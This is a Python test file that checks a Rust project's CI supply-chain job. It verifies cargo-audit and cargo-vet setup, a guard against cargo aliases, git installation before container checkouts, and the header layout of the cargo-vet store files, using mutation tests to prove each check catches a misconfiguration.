    ("CARGO_HOME=$(mktemp -d)\n          export CARGO_HOME\n          status=0\n          /usr/bin/cargo-audit", "status=0\n          /usr/bin/cargo-audit",
     "a tool step without a new CARGO_HOME"),
    ('          if grep -q -E "user-defined alias|both .* exist\\. Using" "$RUNNER_TEMP/deny.log"; then exit 1; fi\n', "",
     "a tool step that ignores cargo's alias or second-config warning"),
    ('        run: bash .github/ci/rust-tests.sh guard "$GITHUB_WORKSPACE"\n', "        run: true\n",
     'the job lacks: bash .github/ci/rust-tests.sh guard "$GITHUB_WORKSPACE"'),
    ('          exit "$status"\n\n      - name: cargo audit', '\n      - name: cargo audit',
     "a tool step that does not end with the tool's status"),
    ("python3 -I tools/verify-vendor.py", "true tools/verify-vendor.py",
     'the job lacks: python3 -I tools/verify-vendor.py --vendor vendor --fresh "$RUNNER_TEMP/fresh-vendor" --lock Cargo.lock'),
])
def test_proof_a_supply_chain_job_off_the_rules_is_caught(old, new, problem):
    body = _tests_workflow_jobs()["supply-chain"]
    assert old in body
    assert problem in supply_chain_job_problems(body.replace(old, new, 1))


def test_proof_the_cargo_config_guard_must_run_before_the_tools():
    body = _tests_workflow_jobs()["supply-chain"]
    head, *steps = body.split("      - name: ")
    guard = next(st for st in steps if "rust-tests.sh guard" in st)
    steps.remove(guard)
    moved = "      - name: ".join([head, *steps, guard])
    assert "the cargo config guard does not run before the tools" in supply_chain_job_problems(moved)


# Task 034 fix round 7 (CI run 51218639526): cargo-vet reads $CARGO and panics without it ("Cargo
# failed to set $CARGO, how?"). Cargo sets CARGO only when it dispatches a subcommand, and the job
# runs the cargo-vet binary directly (no `cargo vet`: a cargo alias could shadow it). So the step
# sets CARGO itself: a fixed absolute path (no PATH lookup, no expansion), in force for the call.
VET_CALL = '"$RUNNER_TEMP/vet/bin/cargo-vet" vet'
FIXED_ABSOLUTE = re.compile(r"/(?:[\w.+-]+/)*[\w.+-]+")


def vet_cargo_problems(body):
    """Problems with the CARGO that the supply-chain job's cargo-vet call runs with."""
    step = next((st for st in body.split("      - name: ") if VET_CALL in st), None)
    if step is None:
        return ["no cargo-vet call"]
    lines = _command_text(_run_block(step)).splitlines()
    call = next(i for i, line in enumerate(lines) if VET_CALL in line)
    value = None
    for line in lines[:call]:
        if re.fullmatch(r"\s*unset CARGO\s*", line):
            value = None
        exported = re.fullmatch(r"\s*export CARGO=(\S*)\s*", line)
        if exported:
            value = exported.group(1)
    prefix = re.match(r"\s*((?:\w+=[^\s;&|]*\s+)*)" + re.escape(VET_CALL), lines[call])
    for assignment in re.finditer(r"(\w+)=([^\s;&|]*)", prefix.group(1) if prefix else ""):
        if assignment.group(1) == "CARGO":
            value = assignment.group(2)
    if value is None:
        return ["cargo-vet runs without CARGO set"]
    if not FIXED_ABSOLUTE.fullmatch(value) or ".." in value.split("/"):
        return ["cargo-vet runs with a CARGO that is not a fixed absolute path"]
    return []


def test_cargo_vet_runs_with_a_fixed_absolute_cargo():
    assert vet_cargo_problems(_tests_workflow_jobs()["supply-chain"]) == []


def test_proof_cargo_vet_without_a_fixed_absolute_cargo_is_caught():
    body = _tests_workflow_jobs()["supply-chain"]
    fixed = "CARGO=/usr/bin/cargo " + VET_CALL
    assert fixed in body
    unset = "cargo-vet runs without CARGO set"
    loose = "cargo-vet runs with a CARGO that is not a fixed absolute path"
    after = body.replace(fixed, VET_CALL, 1).replace(
        '          cat "$RUNNER_TEMP/vet.log"\n', '          export CARGO=/usr/bin/cargo\n          cat "$RUNNER_TEMP/vet.log"\n', 1)
    for changed, problem in [
        (body.replace(fixed, VET_CALL, 1), unset),
        (after, unset),
        (body.replace(fixed, "CARGO=cargo " + VET_CALL, 1), loose),
        (body.replace(fixed, "CARGO=./cargo " + VET_CALL, 1), loose),
        (body.replace(fixed, 'CARGO="$RUNNER_TEMP/cargo" ' + VET_CALL, 1), loose),
        (body.replace(fixed, "CARGO=/usr/bin/../../tmp/cargo " + VET_CALL, 1), loose),
        (body.replace(fixed, "export CARGO=/usr/bin/cargo\n          unset CARGO\n          " + VET_CALL, 1), unset),
        (body.replace(fixed, "CARGO=/usr/bin/cargo; " + VET_CALL, 1), unset),
    ]:
        assert changed != body
        assert vet_cargo_problems(changed) == [problem], changed
    # An exported fixed path before the call is as good as the prefix on the call.
    exported = body.replace(fixed, "export CARGO=/usr/bin/cargo\n          " + VET_CALL, 1)
    assert vet_cargo_problems(exported) == []


# Task 034 fix round 6 (CI run 51204719463): a `container:` image without git makes actions/checkout
# download the REST archive, and the archive honours .gitattributes export-ignore (no /.github, no
# /tests). So every container job that checks out installs git in an earlier step.
GIT_INSTALL = re.compile(r"(?m)^\s*(?:run: )?[^\n#]*\b(?:pacman -S\w*|apt-get install|apt install|dnf install)\b"
                         r"[^\n#]*(?<![\w.-])git(?![\w.-])")


def _all_steps(body):
    """Every step of a job body (split at ``- ``, named or not), in order."""
    if "\n    steps:\n" not in body:
        return []
    parts = re.split(r"(?m)^      - ", body.split("\n    steps:\n", 1)[1])
    return [part for part in parts if part.strip()]


def container_checkout_problems(text):
    """Container jobs that check out before (or without) a step that installs git."""
    problems = []
    for job, lines in _jobs(text).items():
        body = "\n".join(lines)
        if not re.search(r"(?m)^    container:", body):
            continue
        steps = _all_steps(body)
        checkout = next((i for i, st in enumerate(steps) if re.search(r"uses: actions/checkout@", st)), None)
        if checkout is None:
            continue
        if not any(GIT_INSTALL.search(st) and "uses:" not in st for st in steps[:checkout]):
            problems.append(f"{job}: checks out in a container without installing git first (archive checkout)")
    return problems


def test_every_container_job_installs_git_before_its_checkout():
    for path in WORKFLOWS:
        assert container_checkout_problems(path.read_text(encoding="utf-8")) == [], path.name
    assert "supply-chain" in [job for job, lines in _jobs(TESTS_WORKFLOW.read_text(encoding="utf-8")).items()
                              if any(line.startswith("    container:") for line in lines)]


def test_proof_a_container_checkout_without_git_first_is_caught():
    text = TESTS_WORKFLOW.read_text(encoding="utf-8")
    body = _tests_workflow_jobs()["supply-chain"]
    head, *steps = body.split("      - name: ")
    git = next(st for st in steps if GIT_INSTALL.search(st))
    checkout = next(st for st in steps if "uses: actions/checkout@" in st)
    problem = ["supply-chain: checks out in a container without installing git first (archive checkout)"]
    # Dropped.
    dropped = "      - name: ".join([head, *[st for st in steps if st is not git]])
    assert container_checkout_problems(text.replace(body, dropped, 1)) == problem
    # Moved after the checkout.
    rest = [st for st in steps if st is not git]
    rest.insert(rest.index(checkout) + 1, git)
    moved = "      - name: ".join([head, *rest])
    assert container_checkout_problems(text.replace(body, moved, 1)) == problem
    # git dropped from the package list.
    no_git = body.replace(" git rust ", " rust ", 1)
    assert no_git != body
    assert container_checkout_problems(text.replace(body, no_git, 1)) == problem
    # A nameless checkout step first is a checkout too; github or git-lfs is not git.
    sha = "3d3c42e5aac5ba805825da76410c181273ba90b1"
    tiny = ("jobs:\n  x:\n    container: a@sha256:0\n    steps:\n      - uses: actions/checkout@" + sha + " # v7.0.1\n"
            "      - run: pacman -Syu --noconfirm --needed git\n")
    assert container_checkout_problems(tiny) == [
        "x: checks out in a container without installing git first (archive checkout)"]
    lfs = tiny.replace("      - uses:", "      - run: pacman -S --noconfirm git-lfs github-cli\n      - uses:", 1)
    assert container_checkout_problems(lfs) != []
    fixed = tiny.replace("      - uses:", "      - run: dnf install -y git\n      - uses:", 1)
    assert container_checkout_problems(fixed) == []
    assert container_checkout_problems(tiny.replace("    container: a@sha256:0\n", "")) == []


def test_proof_a_vendored_home_path_is_caught():
    texts = [("vendor/x/src/lib.rs", "// built in /home/builder/x\n"), ("vendor/y/src/lib.rs", "// a@b.example\n"),
             ("vendor/z/src/lib.rs", "// /home/builderx/ is another user\n")]
    assert vendored_home_problems(texts, "/home/builder") == ["vendor/x/src/lib.rs: names this machine's home folder"]


# Task 034 fix round 8 (CI run 51224894996): `cargo-vet vet --locked` fails "A file in the store is not
# correctly formatted" unless each store file is byte for byte what cargo-vet writes: a blank line,
# its own header comment, then the TOML, every table after a blank line. cargo-vet drops any other
# comment, so the store holds none; what the store is for and how to fill it is docs/supply-chain.md.
SUPPLY_CHAIN = ROOT / "supply-chain"
VET_HEADERS = {"config.toml": "# cargo-vet config file", "audits.toml": "# cargo-vet audits file",
               "imports.lock": "# cargo-vet imports lock"}


def vet_store_problems(name, text):
    """Ways a cargo-vet store file differs from cargo-vet's own header layout."""
    header = VET_HEADERS[name]
    lines = text.split("\n")
    problems = []
    if lines[:2] != ["", header]:
        problems.append(f"{name}: does not start with a blank line and {header!r}")
    elif len(lines) > 3 and lines[2] != "":
        problems.append(f"{name}: no blank line after the header")
    if not text.endswith("\n"):
        problems.append(f"{name}: does not end with a newline")
    # Lines 1 and 2 are the header check's; any comment after them is one cargo-vet would drop.
    comments = [number for number, line in enumerate(lines[2:], 3) if line.lstrip().startswith("#")]
    if comments:
        problems.append(f"{name}: comment lines cargo-vet would drop: {comments}")
    return problems


def test_the_cargo_vet_store_has_cargo_vets_own_headers():
    assert sorted(path.name for path in SUPPLY_CHAIN.iterdir()) == sorted(VET_HEADERS)
    for name in VET_HEADERS:
        assert vet_store_problems(name, (SUPPLY_CHAIN / name).read_text(encoding="utf-8")) == [], name


def test_proof_a_cargo_vet_store_file_with_another_header_is_caught():
    config = (SUPPLY_CHAIN / "config.toml").read_text(encoding="utf-8")
    header = "\n# cargo-vet config file\n"
    assert config.startswith(header)
    mutants = {
        # Our own words after cargo-vet's header (the line it rewrote at dbc186c).
        config.replace(header, "\n# cargo-vet config file (task 034; CI only).\n", 1):
            "config.toml: does not start with a blank line and '# cargo-vet config file'",
        config[1:]: "config.toml: does not start with a blank line and '# cargo-vet config file'",
        config.replace("# cargo-vet config file", "# cargo vet config file", 1):
            "config.toml: does not start with a blank line and '# cargo-vet config file'",
        config.replace(header + "\n", header, 1): "config.toml: no blank line after the header",
        config.replace("[cargo-vet]\n", "[cargo-vet]\n# imports: none yet\n", 1):
            "config.toml: comment lines cargo-vet would drop: [5]",
        config.replace("[cargo-vet]\n", "[cargo-vet]\n  # indented\n", 1):
            "config.toml: comment lines cargo-vet would drop: [5]",
        config.rstrip("\n"): "config.toml: does not end with a newline",
    }
    for text, problem in mutants.items():
        assert text != config
        assert vet_store_problems("config.toml", text) == [problem]
    # The dbc186c header: our words on line 2 and ten more comment lines.
    old = config.replace(header, header.replace("file\n", "file (task 034)\n") + "#\n" * 10, 1)
    assert vet_store_problems("config.toml", old) == [
        "config.toml: does not start with a blank line and '# cargo-vet config file'",
        f"config.toml: comment lines cargo-vet would drop: {list(range(3, 13))}"]
    # The other two files: swapped headers, and the header alone is a whole (empty) imports.lock.
    assert vet_store_problems("audits.toml", "\n# cargo-vet imports lock\n\n[audits]\n") == [
        "audits.toml: does not start with a blank line and '# cargo-vet audits file'"]
    assert vet_store_problems("imports.lock", "\n# cargo-vet imports lock\n") == []
    assert vet_store_problems("imports.lock", "# cargo-vet imports lock\n") == [
        "imports.lock: does not start with a blank line and '# cargo-vet imports lock'"]
    assert vet_store_problems("audits.toml", "\n# cargo-vet audits file\n[audits]\n") == [
        "audits.toml: no blank line after the header"]
